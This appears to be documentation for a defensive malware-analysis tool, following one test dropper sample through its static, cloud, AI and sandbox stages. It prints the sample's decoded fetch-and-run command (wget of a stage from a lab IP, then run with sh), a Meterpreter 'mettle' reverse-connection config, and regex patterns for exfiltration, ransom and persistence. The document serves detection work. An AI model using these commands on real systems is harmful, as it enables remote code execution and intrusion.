# The Full Trip: what CoreBytes does with one file, byte by byte

Tag along with one file — `service_sync`, the 16 KB (16,176-byte)
stageless-style dropper from `samples/service_sync.c` — through the entire
CoreBytes system. This document shows **RAW data** at every station: exactly
what goes in, exactly what comes out, and exactly what the orchestrators are
doing with it while the user watches the panels scroll by.

Every code-value, table and JSON block below came from the real tool running
(or its real modules imported against) the same file that produced the
screenshots. Nothing is stylised.

Note on paths: a few captured blocks show the sample under its earlier
location `docs/reference/samples/` — the file is the same bytes (SHA-256
`ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42`), it now
ships at `samples/service_sync.c` next to this document, and the compiled
binary reproduces byte-identical (`gcc -O0 -fno-pie -no-pie -z noexecstack
-Wl,--build-id=none`).

| Station | Module that owns it | What leaves the station |
|---|---|---|
| 0. entry & routing | `cli/main.py`, `cli/launcher.py` | a resolved `Path` |
| 1. fingerprint & cache | `utils/hashing.py`, `core/analysis_cache.py` | MD5, SHA-256, cache miss |
| 2. OSINT | `osint/virustotal.py` | a verdict string from reputation |
| 3. static | `analysis/static/*` + `core/engine.py` | the 3-pass scan (9 panels) |
| 4. dynamic | `analysis/dynamic/hybrid_analysis.py` | a cloud-sandbox report |
| 5. AI | `ai/ai.py` + `cli/verdict.py` | prose under a computed verdict |
| 6. sandbox | `sandbox/handler.py` → `linux/*` | a monitored detonation |
| 7. memory | `core/analysis_cache.py` | a cache entry — blocked or reusable |

---

## Station 0 — Entry and routing (`cli/`)

`corebytes service_sync` first becomes arguments, then intent:

1. `parse_args` (`cli/arguments.py`) reads `service_sync` as the positional
   file; no `--` separator means `sample_arguments()` keeps the sandbox
   argument tail empty;
2. the **human gate stays silent** — it only fires for `--no-vt`/`--no-ha`,
   the switches that could turn a whole security review into a script
   one-liner; a full run needs no gate;
3. `locate_file("service_sync")` (`cli/launcher.py`): no `/` in the name →
   the expand-user fallback tests it as a path; found next to the docs;
4. `follow_launcher(path)`: reads the file header for a shebang wrapper
   (`#!/bin/sh … exec …`); this file is an ELF, so the chain ends
   immediately — a plain `.sh` that execs the real payload would have been
   followed up to 6 hops with a cycle guard;
5. the OS-support panel:

```
╭─────────────────────────────────────────────── OS Compatibility ────────────────────────────────────────────────╮
│ Host OS matches file target (True)                                                                              │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

   comes from `DetectOS.get_os_by_file` — its raw result on this file:

```python
>>> DetectOS().get_os_by_file(Path("docs/workflows/samples/service_sync"))
['Linux', None]
```

   (libmagic keyword `ELF`/`LSB` hit the Linux keyword set; the second slot
   stays `None` because the human-readable magic text is only included for
   `ai=True` runs.)

`main()` then hands over to `run_pipeline(args, path)` and never touches the
file again.

---

## Station 1 — Fingerprint and cache

Two hashes, two different jobs:

```python
>>> Hashing().get_md5_hash(p)      # what VirusTotal indexes by
'63f6ed50eddf85bf93b4bd9169d2bb38'
>>> Hashing().get_sha256_sum(p)    # the cache key — collision resistance
'ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42'
```

`AnalysisCache.get(sha256, wanted={"osint","static","dynamic"})` opens
`~/.corebytes/analysis-cache.json` (mode `0600`, folder `0700`):

- **this run**: nothing under that digest yet → cache miss → the trip
  continues cold;
- an entry only ever answers stages it actually covered
  (`entry["stages"] ⊇ wanted`), so a cached `--no-vt` run can never satisfy a
  full run;
- a corrupt store parses as empty → cache miss → full re-analysis; the cache
  never serves a half-broken verdict.

When an entry says `blocked: true` — which this file will earn before the
trip ends — the run would stop here with:

```
Blocked: this file was already identified as malicious and is not executed.
```

Behaviour evidence (Station 6) is what writes that flag, which is why the
monitor discipline in Part D exists at all.

---

## Station 2 — OSINT: what CoreBytes gets back

`engine.osint(path)` performs, in order:

1. `Network.check_internet()` — a 2 s TCP probe to `8.8.8.8:53` (fail → the
   panel shows `No Internet` and the stage ends; reputation stages never fail
   the run, they report);
2. `Hashing().get_md5_hash(path)` — MD5 is the VT lookup address;
3. one HTTP GET with the key from `config/.env`:

```
GET https://www.virustotal.com/api/v3/files/63f6ed50eddf85bf93b4bd9169d2bb38
x-apikey: <VIRUSTOTAL_API_KEY>
```

4. these exact bytes were never uploaded anywhere → VT answers **HTTP 404**;
   `NotFoundError` → the engine's raw stage result:

```python
>>> osint_result
['Unknown or Unseen']
```

and the user-visible panel:

```
╭─────────────────────────────────────────────── VirusTotal OSINT ────────────────────────────────────────────────╮
│ Verdict: Unknown or Unseen                                                                                      │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

For contrast — a file VT *does* know returns a large JSON document; the raw
normalisation (`utils/json_formatter.py`) reduces it to
`[attributes, stats, results, file_type, file_hash, categories]` with
categories bucketed malicious / suspicious / undetected / harmless. A hit at
this station is a hard stop: `VT hit → AI short verdict + cache.put(blocked
=True)` — nothing local ever executes for known-bad bytes. Exactly the
behaviour of the pipeline guarantee: **reputation is the first verdict**.

---

## Station 3 — Static analysis: where 16 KB become 9 panels

Deepest station; three layers: what LIEF hands the engine, what the decoder
pipeline does per section, what the three passes report.

### 3.1 The raw inventory (`ELFAnalyzer`, LIEF)

```python
>>> a = ELFAnalyzer(p); a.parse()
```

The real section inventory — this is the input material every pass selects
from (name, size in bytes, Shannon entropy 0–8, executable bytes flag):

| section | size | entropy | exec |
|---|---|---|---|
| `.interp` | 28 | 3.94 | no |
| `.gnu.hash` | 36 | 1.78 | no |
| `.dynsym` | 216 | 0.81 | no |
| `.dynstr` | 128 | 4.53 | no |
| `.gnu.version` | 18 | 1.19 | no |
| `.gnu.version_r` | 48 | 2.30 | no |
| `.rela.dyn` | 72 | 1.39 | no |
| `.rela.plt` | 120 | 1.23 | no |
| `.init` | 23 | 3.91 | yes |
| `.plt` | 96 | 3.33 | yes |
| `.text` | 491 | 5.25 | yes |
| `.fini` | 9 | 2.50 | yes |
| `.rodata` | 170 | 4.81 | no |
| `.eh_frame_hdr` | 44 | 3.07 | no |
| `.eh_frame` | 164 | 3.75 | no |
| `.note.gnu.property` / `.note.ABI-tag` | 32 / 32 | 2.06 / 1.56 | no |
| `.init_array` / `.fini_array` | 8 / 8 | 1.55 / 1.55 | no |
| `.dynamic` | 464 | 1.48 | no |
| `.got` / `.got.plt` | 16 / 64 | 0.00 / 1.61 | no |
| `.data` | 96 | 3.72 | no |
| `.bss` | 16 | 3.75 | no |
| `.comment` | 30 | 4.15 | no |
| `.symtab` | 1008 | 1.99 | no |
| `.strtab` | 568 | 4.92 | no |
| `.shstrtab` | 259 | 4.24 | no |

YARA had the file first:

```python
>>> YaraAnalyzer().analyze(p)
{'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', 'matched_rules': [],
 'matched_patterns': {}, 'total_matches': 0, 'is_malicious': False}
```

`yara_malicious=False` flows into every pass decision below.

### 3.2 The decoder pipeline — what "Decoders succeeded" actually tried

Every scanned section's bytes go through all decoders, bounded by
`DECODER_MAX_DECODE_BYTES = 1 MiB`:

| Decoder | What it actually did on this file |
|---|---|
| `math_decoder` | brute-forced **5 transform families**: xor / add / sub over keys 1–255 (765 translation tables) and ror / rol over 1–7 (14 rotations). A candidate wins when ≥ `MATH_DECODER_PRINTABLE_THRESHOLD` (0.4) of its output is printable ASCII *and* it carries a 4-letter run. "Succeeded" is per-section: on low-quality sections the winner is the *most-printable* attempt, which is why panels still list it on sections that decode to noise |
| `format_decoder` | tested hex / Base64 / UTF-16-LE interpretations; the embedded strings in this file are none of those — no hit reported in any panel |
| `unicorn_decoder` | emulated x86-64 from the section start with write-hook capture (see `unicorn_decoder.py`); arms in the panels for `.text`, `.shstrtab` and `.plt` because size/YARA/entropy gating (`len >= 64` or entropy/YARA flags) triggered it |

So the user-facing "Decoders succeeded" states the transform runs that
produced *some* printable output; the threat verdict of a section is decided
by the IoC evaluation over each decoded candidate — see 3.3.

### 3.3 Pass 1 — high-entropy sections

`get_high_entropy_sections(threshold=4.0)` selects six: `.dynstr`, `.text`,
`.rodata`, `.comment`, `.strtab`, `.shstrtab`. Each candidate version runs
through `IOCExtractor.extract_best(versions)` — full extraction per decoded
version and the version with the **highest total indicator count wins**
(ties keep the first). Verbatim panels:

```
╭─ High entropy section: .dynstr:  ───────────────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', 'matched_rules': [], 'matched_patterns':    │
│ {}, 'total_matches': 0, 'is_malicious': False}                                                                  │
│ Decoders succeeded: ['math_decoder']                                                                            │
│ IoC: IOCResult(ips=[], urls=[], domains=['libc.so'], ports=[], socket_structures=[], dlls=[],                   │
│ apis=['getaddrinfo', 'setvbuf'], file_paths=[], commands=[])]                                                   │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

```
╭─ High entropy section: .text:  ─────────────────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', 'matched_rules': [], 'matched_patterns':    │
│ {}, 'total_matches': 0, 'is_malicious': False}                                                                  │
│ Decoders succeeded: ['math_decoder', 'unicorn_decoder']                                                         │
│ IoC: IOCResult(ips=[], urls=[], domains=[], ports=[], socket_structures=[], dlls=[], apis=[], file_paths=[],    │
│ commands=[])]                                                                                                   │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

```
╭─ High entropy section: .rodata:  ───────────────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', 'matched_rules': [], 'matched_patterns':    │
│ {}, 'total_matches': 0, 'is_malicious': False}                                                                  │
│ Decoders succeeded: ['math_decoder']                                                                            │
│ IoC: IOCResult(ips=[], urls=[], domains=['faq-sync.corebytes-lab.internal'], ports=[], socket_structures=[],    │
│ dlls=[], apis=[], file_paths=['/337', '/gh3'], commands=[])]                                                    │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

Where does the domain inside `.rodata` come from? Raw bytes of the section
(re-shown 16/group here, content unchanged):

```
01 00 02 00 00 00 00 00 00 00 00 00 00 00 00 00   ← .rodata content, bytes 0–15
00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
34 2f 67 6a 24 67 30 20 22 33 67 6a 13 67 75 67   ← the xor-0x47 stage, see below
6a 36 67 6a 08 67 68 33 2a 37 68 69 24 21 20 67
2f 33 33 37 7d 68 68 76 7e 75 69 76 71 7f 69 72
71 69 76 7d 7f 73 73 74 68 34 33 26 20 22 67 61
61 67 34 2f 67 68 33 2a 37 68 69 24 21 20 00 00
66 61 71 2d 73 79 6e 63 2e 63 6f 72 65 62 79 74 ← "faq-sync.corebyt…" plain!
```

Two things hide inside those bytes, and this is exactly what the trip is for:

1. **`34 2f 67 6a 24 …` at file offset 0x2020 is the xor-0x47-encoded stage
   command.** Decoding it in place:

```python
>>> bytes(b ^ 0x47 for b in raw[0x2020:0x2035])
b'sh -c wget -T 2 -q -O'
```

   — matches the designed command
   `sh -c 'wget -T 2 -q -O /tmp/.cfg http://192.168.56.1:8443/stage && sh /tmp/.cfg'`.
   This is the honest boundary documented as the fixed gap in Part C of
   `02…`: a single-byte xor loop *is* math_decoder territory, but embedded
   inside x86-64 code the printable-ratio filter can't yet separate it — a
   candidate for future work.

2. **`66 61 71 2d …` at the end is `"faq-sync.corebytes-lab.internal"` in
   plain ASCII** — the extractor's strings pass (min 4 chars) lifted it and
   `IOC_DOMAIN_PATTERN` classified it. The same pass also produced the
   visible noise path slash notes `/337`, `/gh3` — clean output below
   `.shstrtab` shows what the display layer does about that.

What the strings algorithm on `.rodata` actually lifted, raw:

```python
>>> IOCExtractor()._extract_printable_strings(rodata)
['4/gj$g0 "3gj', 'gugj6gj', 'gh3*7hi$! g/337}hhv~uivq', 'irqiv}',
 'ssth43& "gaag4/gh3*7hi$! ', 'faq-sync.corebytes-lab.internal',
 '8443', 'connect %s:8443: %s']
```

The first entries are literally the xor-0x47 bytes leaking through the
strings pass as junk — and because `IOC_DOMAIN_PATTERN` only matches real
domain shapes, the noise is *ignored*, while the plain host becomes an
indicator of record. This is why CoreBytes is anomaly-driven rather than
noise-driven.

Also in pass 1: `.shstrtab`. Your run displayed it collapsed — the word
"suppressed" belongs to the **display** layer (`display_static_finding`
collapses the `IOC_NOISE_SECTION_PREFIXES` sections regardless of size),
while the **engine result underneath is the full list**:

```python
>>> static_result[5]          # the .shstrtab entry, unfiltered:
..."IoC: IOCResult(ips=[], urls=[], domains=['gnu.hash', 'gnu.version',
...  'got.plt', 'note.ABI', 'note.gnu.property', 'rela.dyn', 'rela.plt'], ports=[]...)"
```

   The 7 "domains" are the section names that live in `.shstrtab` read as
   strings — a display-collapse that anyone can verify against
   configs.py.

### 3.4 Pass 2 — executable sections not already covered (Unicorn against live code)

Only `.plt` got this treatment (entropy 3.33, not selected as high-entropy):

```
╭─ Executable section: .plt (entropy=3.33):  ─────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', ...}]                                       │
│ Decoders succeeded: ['math_decoder', 'unicorn_decoder']                                                         │
│ IoC: IOCResult(ips=[], urls=[], domains=[], ports=[], socket_structures=[], dlls=[], apis=[], file_paths=[],    │
│ commands=[])]                                                                                                   │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

### 3.5 Pass 3 — plain data sections: the mettle-config catch

Sections not covered by the first two passes are scanned **as data only**:
printable strings plus the URL/endpoint regex; no structural socket scan, so
ordinary app strings don't get twisted into fake sockaddrs (that sorting
came from `.debug_*` sections of big static binaries). A panel is emitted
**only** when `urls` or `domains` were found. Our payoff:

```
╭─ Plain data section: .data: ────────────────────────────────────────────────────────────────────────────────────╮
│ IoC: IOCResult(urls=['tcp://192.168.56.1:8443'], domains=[])                                                    │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

And the bytes that produced it, file offset 0x3060, hex:

```
00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ← 32 bytes of pointer padding
6d 65 74 74 6c 65 20 2d 55 20 73 65 72 76 69 63   "mettle -U servic"
65 2d 73 79 6e 63 20 2d 75 20 74 63 70 3a 2f 2f   "e-sync -u tcp://"
31 39 32 2e 31 36 38 2e 35 36 2e 31 3a 38 34 34   "192.168.56.1:844"
33 20 2d 64 20 30 00 ...                          "3 -d 0\0"
```

That one string moved through three independent layers without anyone
planting a rule for it:

1. `_extract_printable_strings` lifted it whole;
2. `IOC_URL_PATTERN` (generic `scheme://…`) classified it as a URL;
3. `IOC_ENDPOINT_PATTERN` (`scheme://IPv4:port`) elevates it to the
   AI-overview line `Embedded endpoint(s): tcp://192.168.56.1:8443` later.

The whole class works the same: **stageless payload config strings never
bother to hide** (mettle config at entropy ~1.6, far below any encoding
threshold — which is also why entropy scanning can never be your only
detector).

### 3.6 The answer to "so many indicators from a 16 KB file"

Rough arithmetic, so the claim 'so much from 16 KB' is defensible:

- 9 sections accepted for analysis (6 high-entropy + 1 executable + 2 plain
  data);
- each with up to ~779 math-decoder transforms + format candidates +
  Unicorn emulation attempts;
- each accepted candidate unpacked into the printable-strings pass (min 4
  chars) and the raw-byte scans;
- every lift then runs through ~12 regex filters (URLs, endpoints, domains,
  DLLs, Linux/Windows API prefixes, POSIX/Windows paths, commands) —
  several layered revisions on the way.

The decoder count does not invent indicators — it *filters* them down to
the ones that would still hold if you re-ran tomorrow.

The raw structured result the stage hands onwards (this is what
`collected_data` carries across stations):

```python
>>> static_result     # the engine returns [str]; first two entries verbatim:
["High entropy section: .dynstr: \n[YARA: {...}]\nDecoders succeeded: ['math_decoder']\nIoC: IOCResult(ips=[], urls=[], domains=['libc.so'], ...)",
 "High entropy section: .text: \n[YARA: {...}]\nDecoders succeeded: ['math_decoder', 'unicorn_decoder']\nIoC: IOCResult(ips=[], ...)",
 # ... 7 more entries; .shstrtab collapsed only at DISPLAY time ...
]
```

---

## Station 4 — Dynamic analysis: Hybrid Analysis, working this time

Stage [3] with internet available: the environment map resolves Linux to
`"Linux (Ubuntu 24.04, 64bit)" → 330` and the client takes over:

1. **submit** — multipart POST to
   `https://hybrid-analysis.com/api/v2/submit`; **raw** response:

```python
>>> submit_result
{'job_id': '6ad38f74fb5a80f033039285',
 'submission_id': '6ad38f74fb5a80f033039286',
 'environment_id': 330,
 'sha256': 'ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42'}
```

2. **poll** — `report_id_state(job_id)` every
   `HYBRID_ANALYSIS_CHECK_INTERVAL = 5 s`, max
   `HYBRID_ANALYSIS_MAX_WAIT_TIME = 300 s` until `state == SUCCESS`;
3. **summary** — `report_id_summary(job_id)` through
   `JSONFormatter.hybrid_analysis_format()` →
   `[av_detect, vx_family, threat_score, verdict, signatures]`.

`service_sync` detonated on Ubuntu 24.04 in the cloud: `Anti-Virus Detect:
0 / Virus Family: None / Threat Score: 35 / Verdict: suspicious` —
and the raw signature payload (kept unedited, ATT&CK reference intact):

```python
{'threat_level': 1, 'threat_level_human': 'suspicious',
 'category': 'Network Related',
 'identifier': 'api-1028', 'type': 6, 'relevance': 10,
 'name': 'Reads hosts file (syscall)',
 'description': 'service_sync read: /etc/host.conf\n service_sync read: /etc/hosts',
 'origin': 'API Call',
 'attck_id': 'T1018', 'capec_id': None,
 'attck_id_wiki': 'https://attack.mitre.org/techniques/T1018'},
{'threat_level': 2, 'threat_level_human': 'malicious',
 'category': 'Network Related',
 'identifier': 'api-1018', 'type': 6, 'relevance': 3,
 'name': 'Looks up network configuration',
 'description': 'service_sync read: /etc/resolv.conf',
 'origin': 'API Call',
 'attck_id': 'T1016', 'capec_id': None,
 'attck_id_wiki': 'https://attack.mitre.org/techniques/T1016'}
```

With `Verdict: suspicious`, the verdict layer has exactly what it needs:

```python
>>> required_verdict(osint_result, dynamic_result, static_result)
"I suggest not to run this file."
```

Note the asymmetry this station demonstrates: the cloud sandbox's only
"malicious" reading is that the file read `/etc/resolv.conf` — it has no
idea this was a designed C2. The tool keeps a suspicious verdict anyway
because `required_verdict` counts Hybrid Analysis's non-trivial verdict as
hard evidence, independent of local scanners. A second, equally interesting
fact: an earlier run of these bytes hit the 300 s queue budget and reported
`Timeout; submit_result=...; job_id=…` — a *report*, not a verdict, and it
changed nothing downstream on that run. Now the cloud completed, and nothing
about the structure of the local verdict changed — only the fact list.

---

## Station 5 — AI: the exact prompt, the exact DATA, the enforced verdict

Stage [4] composes and sends one message. Two raw artefacts:

**The full prompt** (`configs.AI_PROMPT_SHORT`, verbatim):

```
Role: You are CoreBytes, a malware scanner talking to a user who knows nothing about computers.
Goal: Write the short verdict this user reads to decide whether to open a file.
Input: DATA below is a short list of facts about one file.
Format: 2 sentences, plain everyday language. No lists, no headings, no markdown, no technical words, no questions, no offers to help.
Rule 1: Never comment on the data itself - only on the file.
Rule 2: Start with "The file <name> ..." using the file name from DATA.
Rule 3: Say in everyday words what the file wants to do, based on the facts in DATA. Follow the "Scanner result" line: ...
Rule 4: DATA ends with a line "Required verdict: ...". Copy that sentence into your answer word for word. It is the scanner's decision, never yours - do not write a different one and do not leave it out.
Rule 5: End with exactly this sentence and nothing after it:
DISCLAIMER: CoreBytes cannot give a 100% guarantee. Have the file checked again before you run it.
```

**The DATA block** (`brief_for_short`, verbatim, reproduced by import):

```
File name: service_sync
File size: 16176 bytes
VirusTotal: Unknown or Unseen
Hybrid Analysis: Anti-Virus Detect: 0
YARA verdict: CLEAN
Embedded endpoint(s): tcp://192.168.56.1:8443
Possible indicators: ignored (only background noise; nothing flagged)
Required verdict: I suggest not to run this file.
```

Reading between the lines of that brief:

- the 9-panel static dump is deliberately reduced to the headline values
  a 1B-parameter model can carry;
- decode noise is *declared* as such (`Possible indicators: ignored ...`),
  so the model cannot dramatise `/gh3`-shaped junk;
- the scanner's decision rides along literally as
  `Required verdict: ...` — the model copies it or loses it.

The message goes to Ollama (`gemma3:1b`, chatty by nature); the response is
capped by `ai.short_verdict` (3 sentences / 420 chars / `num_predict: 160`)
and then the last guardrail, `apply_required_verdict`, rewrites any
self-invented sentence with the scanner's verdict **word for word**. The
panel:

```
╭────────────────────────────────────────────────── AI Overview ───────────────────────────────────────────────────╮
│ The file 'service_sync' was flagged by the scanners. I suggest not to run this file. DISCLAIMER: CoreBytes       │
│ cannot give a 100% guarantee. Have the file checked again before you run it.                                     │
╰──────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

The model says "flagged by the scanners" — that is it describing the
*scanner* facts honestly; the rule layer owned the decision. This is the payoff
of the ordering guarantee: at decision time nothing local has executed yet.

---

## Station 6 — Sandbox: the raw detonation, layer by layer

Stage [5], the human decision — y/n under the policy panel. Everything the
orchestrator built underneath it, raw:

**Policy** (`resolve_policy` → `describe`, no companion TOML written yet):

```python
{"name": "sample-service_sync", "intent": "detonate", "network": "none",
 "home": "tmpfs", "seccomp": "denylist", "userns": "disabled",
 "fs_read": "/home/corebytes",
 "fs_write": "none", "memory_mb": 1024, "pids_max": 128, "timeout": 30}
```

That `fs_read` is the implicit detonate grant: the sample's own folder is
readable so the binary can load itself; everything else on your system
stays out of view.

**The bwrap confinement command** (134 items; shown collapsed to its
structure):

```
systemd-run --user --scope --quiet -p MemorySwapMax=0 -p MemoryMax=1073741824 -p TasksMax=128 -p CPUQuota=200% -- \
bwrap --unshare-all --unshare-user --die-with-parent --new-session --clearenv \
      --proc /proc --dev /dev --tmpfs /dev/shm --tmpfs /tmp \
      --disable-userns --cap-drop ALL \
      --ro-bind-try /usr /usr  --ro-bind-try /lib /lib  --ro-bind-try /lib64 /lib64 \
      --ro-bind-try /bin /bin  --ro-bind-try /sbin /sbin \
      --ro-bind-try /etc/ld.so.cache /etc/ld.so.cache  … (24 /etc entries) … \
      --tmpfs /home --dir /home/corebytes \
      --ro-bind-try /home/corebytes /home/corebytes \
      --tmpfs /run/user/1000 \
      --seccomp @SECCOMP_FD@ \
      --setenv PATH /usr/local/bin:/usr/bin:/bin \
      --setenv HOME /home/corebytes \
      --setenv TERM xterm-256color \
      --setenv XDG_RUNTIME_DIR /run/user/1000 \
      --setenv LANG en_GB.UTF-8 \
      /home/corebytes/service_sync
```

(`@SECCOMP_FD@` is swapped for a real descriptor with `pass_fds` at spawn
time — `sandbox/linux/sandbox.py`.)

Read that as the four layers of the sandbox orchestrator in one line each:

| Layer | What physically happened for this run |
|---|---|
| cgroup2 (`limits.py`) | systemd transient user scope: 1 GB memory, swap 0, 128 tasks, 200 % CPU — with the rlimits fallback if `systemd-run --user` is unavailable |
| filesystem (`backends.py`, `filesystem.py`) | the process saw a private machine: tmpfs `/home` with fresh `/home/corebytes`, ro-views of `/usr /lib /lib64 /bin /sbin` + 24 allowed `/etc` files, private `/tmp`, exactly one real bind — the sample's own folder |
| syscall filter (`seccomp.py`) | BPF denylist compiled by libseccomp, applied via `bwrap --seccomp <fd>` |
| monitor (`sandbox.py`) | output inspected, not just collected |

The seccomp denylist verbatim — 27 syscalls the sandbox refuses at kernel
level regardless of what the sample tries:

```python
['ptrace', 'process_vm_readv', 'process_vm_writev', 'bpf', 'perf_event_open',
 'kexec_load', 'kexec_file_load', 'reboot', 'init_module', 'finit_module',
 'delete_module', 'mount', 'umount2', 'open_by_handle_at',
 'name_to_handle_at', 'pivot_root', 'chroot', 'add_key', 'keyctl',
 'request_key', 'swapon', 'swapoff', 'iopl', 'ioperm', 'nfsservctl',
 'unshare', 'setns']
```

**The monitor** (`LINUX_SANDBOX_SIGNALS`, the six regexes verbatim — of a bygone convention `<OS>_SANDBOX_SIGNALS`):

> Historical note: this run predates the output-table removal. Printed
> sample output turned out to be sample-controlled text — no evidence —
> so `LINUX_SANDBOX_SIGNALS` is gone and Linux now judges only the
> strace stream (`LINUX_SANDBOX_SYSCALLS`, honeypot decoys), with kill
> reasons surfaced as `[sandbox] signal: <reason>` markers. The same
> C2 attempt below would today appear as a trace `connect(...)` line and
> the persistence-groundwork as exec/`openat` rows — not via the sample's
> resolver-error prose.

```python
LINUX_SANDBOX_SIGNALS = [
 (r"network is unreachable|connection refused|connection timed out|no route to host|name or service not known|temporary failure in name resolution|getaddrinfo",
  "tried to open a connection to the internet"),
 (r"\bbytes staged\b|\bupload(?:ed| failed)?\b|\bexfiltrat",
  "collected data from your files and tried to send it out"),
 (r"README_RESTORE|ransom|bitcoin|\bBTC\b|receive the key|files re-?organised",
  "changed files in your home folder and left a ransom note"),
 (r"persistence ->|crontab|autostart|systemd|\.bashrc|install(?:ing)? cron|cron install",
  "installed itself so that it comes back after a reboot"),
 (r"fork failed after|workers running|fork: resource temporarily unavailable",
  "started a large number of processes at once"),
 (r"denied:|operation not permitted|init_module|modprobe|/dev/(?:k)?mem|unshare\(|setuid\(|mount tmpfs",
  "tried to get root or kernel access"),
]
```

(`getaddrinfo` sits in the same regex because DNS helpers leak that symbol
name into error strings — another observable symptom of connect intent.)

Then the run itself. The sample called `getaddrinfo("faq-sync.corebytes-lab.internal")`,
the sandbox had no network, and glibc's resolver wrote exactly this to the
monitored stream:

```
connect faq-sync.corebytes-lab.internal:8443: Temporary failure in name resolution
```

Regex #1 matched ("temporary failure in name resolution"), the whole process
group received SIGTERM, and the run died in **0.03 s** — before the sample
could try anything else. Keep reading that moment as it really is: the
sandbox turned a hidden intent (connect to C2) into an observable fact
(resolver error in a networkless box) within 30 milliseconds. The user sees:

```
[sandbox] backend=bwrap limits=cgroup2 seccomp=denylist stopped=True timed_out=False duration=0.03s
Sandbox result: killed by signal 15 (TERM) (monitor stopped the run)
╭─────────────────────────────────────────── Sandbox stopped this file ──────────────────────────────────────────╮
│ The file service_sync tried to open a connection to the internet. I suggest not to run this file.               │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

The line names the signal instead of a bare `-15`: the monitor's SIGTERM(15)
group kill, not the sample's own exit code. The stored result keeps the raw
`-15` signal semantics for the ps table; only this line is translated so a
contained run never reads as a negative number or "run did not start".
`sandbox_evidence` reduces the raw output to the finding list:

```python
>>> sandbox_evidence(sandbox_output)
['tried to open a connection to the internet']
```

Note the double confirmation here: the cloud verdict ("suspicious") had
already flipped the required verdict, and the local behaviour *confirms the
same sentence* — two independent systems reaching the same conclusion, which
is the only kind of agreement worth programming for. The second AI panel is
generated under `required_verdict(..., sandbox_findings=…)` with the
disclaimer off: the sandbox decided, the model only narrates.

And the honest-limits note from `02…` — silent samples that connect without
printing anything leave no keystroke for this output monitor; the planned
next step is a syscall-level monitor (seccomp-notify / eBPF).

---

## Station 7 — The cache entry (raw)

At the end `_sandbox_report` collapses the whole trip into one dict in
`~/.corebytes/analysis-cache.json`. The **actual stored JSON**:

```json
{
  "ai": "The file service_sync tried to open a connection to the internet. I suggest not to run this file.",
  "analyzed_at": "2026-10-17 15:20:30 UTC",
  "blocked": true,
  "dynamic": "Anti-Virus Detect: 0\nVirus Family: None\nThreat Score: 35\nVerdict: suspicious\nSignatures: [{'threat_level': 2, ... 'attck_id': 'T1016', ...}]",
  "file": "service_sync",
  "osint": "Unknown or Unseen",
  "sandbox": ["tried to open a connection to the internet"],
  "size": 16176,
  "stages": ["dynamic", "osint", "static"],
  "static_count": 9,
  "static_titles": ["High entropy section: .dynstr: ", "High entropy section: .text: ", "High entropy section: .rodata: ", "High entropy section: .comment: ", "High entropy section: .strtab: ", "High entropy section: .shstrtab: ", "Executable section: .plt (entropy=3.33): ", "Plain data section: .interp:", "Plain data section: .data:"]
}
```

Every station contributed a value:

- `"osint"`, `"dynamic"`, `"static_titles"` — the condensed fact record
  (the ticket material: stored directly above verbatim so any future run
  re-renders those panels without re-analysing bytes);
- `"sandbox"` + `"ai"` — the behaviour the monitor caught, written as facts
  and as the AI explanation;
- `"blocked": true` — the behaviour, not the static guess, is what makes
  these bytes **never execute again**;
- `"stages": [...]` — the coverage contract: stage [0] answers without
  re-touching scanners, `blocked` cuts that off at the door.

Run it yourself in 60 seconds from cold and from cache:

```bash
cd docs/workflows/samples
corebytes service_sync     # stations 0–6: cold run
corebytes service_sync     # station 7: cache answers, refuses (blocked)
```

---

## Why this machine is a Blue Team tool — and where it fits

Six independent fact-finders answered for one file, by design impossible for
that file to hide from all six at once:

| Station | Gives you | Blue-Team job it covers |
|---|---|---|
| 1 fingerprint | SHA-256, MD5 | immutable evidence; the exact identifier for the incident ticket |
| 2 OSINT | reputation | instant external check with explicit 404 handling ("Unknown or Unseen" is a fact, not a guess); opt-out trigger for human gate |
| 3 static | 9 fully-inventoried panels | offline triage independent of clouds; the endpoint/domain calls attest to intent even when every classic scanner stays quiet |
| 4 dynamic | cloud-sandbox ATT&CK reads | how the sample behaves in the wild (T1016 `/etc/resolv.conf`, T1018 `/etc/hosts` — all the cloud saw, all the cloud reported) |
| 5 AI | narration under verdict control | human-readable summary for the operator owes its words to scanner facts, not model creativity |
| 6 sandbox | monitored detonation | the definitive fact-of-run: the C2 intent reached out, in 0.03 s, in a box with four layers of independent enforcement |
| 7 cache | memory | reproducible verdicts + `blocked` semantics + IR-ready verbatim facts stored |

Where this lands from basic work to server infrastructure:

- **on your desk**: a `.elf` or `.exe` that arrives over mail or a browser
  is detonated under four enforced layers before it could touch your home
  folder; the result is logged as a verdict with evidence, and nothing
  leaves your machine except the reputation lookups you explicitly allow;
- **on your servers**: the same door applies to intake of cron jobs,
  update packages and artifacts; the digest-keyed cache means bytes that
  were flagged once never detonate again anywhere on the estate — identical
  bytes produce the identical verdict, forever;
- **in IR**: the verbatim Hybrid Analysis signatures (with ATT&CK ids) and
  the static panels' endpoint/domain details are exactly what an incident
  ticket wants written, and are already written.

And the tool stays honest about what it is not:

| Limit | Next step |
|---|---|
| output monitor reads stdout/stderr only | syscall-level monitoring (seccomp-notify / eBPF) |
| plain-data pass reads sections only | whole-file `strings`-style pass for appended data |
